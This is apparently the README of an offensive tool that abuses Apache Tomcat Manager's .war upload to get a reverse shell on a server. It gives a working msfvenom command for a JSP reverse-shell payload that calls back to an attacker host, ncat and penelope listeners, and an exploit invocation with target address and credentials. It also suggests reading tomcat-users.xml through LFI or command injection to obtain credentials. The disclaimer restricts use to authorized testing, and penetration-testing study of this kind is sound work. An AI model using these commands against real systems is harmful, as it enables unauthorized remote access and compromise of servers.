<h1 align="center">Apache Tomcat Manager Abuse</h1>

This script is designed to take advantage of <b>Apache Tomcat</b>'s ability to deploy an application through the Manager by uploading a `.war` file. This script is intended for use after valid credentials for the Manager have been obtained.

<p align="center">
  <img src="https://img.shields.io/badge/Python-3776AB?style=flat-square&logo=python&logoColor=white">
  <img src="https://img.shields.io/badge/Apache%20Tomcat-F8DC75?style=flat-square&logo=apachetomcat&logoColor=black">
  <img src="https://img.shields.io/badge/Linux-FCC624?style=flat-square&logo=linux&logoColor=black">
  <img src="https://img.shields.io/badge/HTTP-005571?style=flat-square&logo=http&logoColor=white">
</p>

## How to Obtain Valid Credentials?
In this case, I haven't focused on demonstrating or automating the process of obtaining valid credentials for the Apache Tomcat Manager.

<p style="background-color: #ff5e0024; border: 2px solid #9b3900e4 ; padding: 6px; border-radius: 5px; color: #fb8f50e4; font-style: italic;">It is assumed that valid credentials are already available, and an attempt is made to gain a foothold on the target server
</p>

However, one of the simplest techniques for obtaining credentials is to read the <code>tomcat-users.xml</code> file in the Apache Tomcat configuration. This file can be read if a vulnerability—such as <b>LFI</b>, <b>command injection</b> or <b>default credentials</b>, among others—is found on the server.

# Usage

### Description
The following exploit allows you to gain a reverse shell on a web server running <b>Apache Tomcat</b>. It takes advantage of the feature that allows you to deploy a web application by uploading a <b>.war</b> file.

### Tested Version
This exploit has been tested on Apache Tomcat version:
- `11.0.1`

### Execution
#### Generate a reverse shell with <b>msfvenom</b>:
```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=172.18.45.24 LPORT=443 -f war -o shell.war
```

#### Listen for the reverse shell:
Penelope Github: https://github.com/brightio/penelope
```bash
penelope -p 443
```
or 
```bash
ncat -lkvnp 443
```

#### Execute the exploit:
```bash
py .\exploit.py -t 172.18.45.60 -p 8080 -f .\shell.war -U student -P HappyNewYear2026
```

# Disclaimer
This tool is intended solely for authorized security testing, penetration testing, and educational purposes. Only use it on systems and environments for which you have explicit permission to conduct security assessments.

The author assumes no responsibility for any damage, data loss, service disruption, unauthorized access, or legal consequences resulting from the misuse of this tool. The user is solely responsible for ensuring that its use complies with all applicable laws, regulations, and authorization requirements.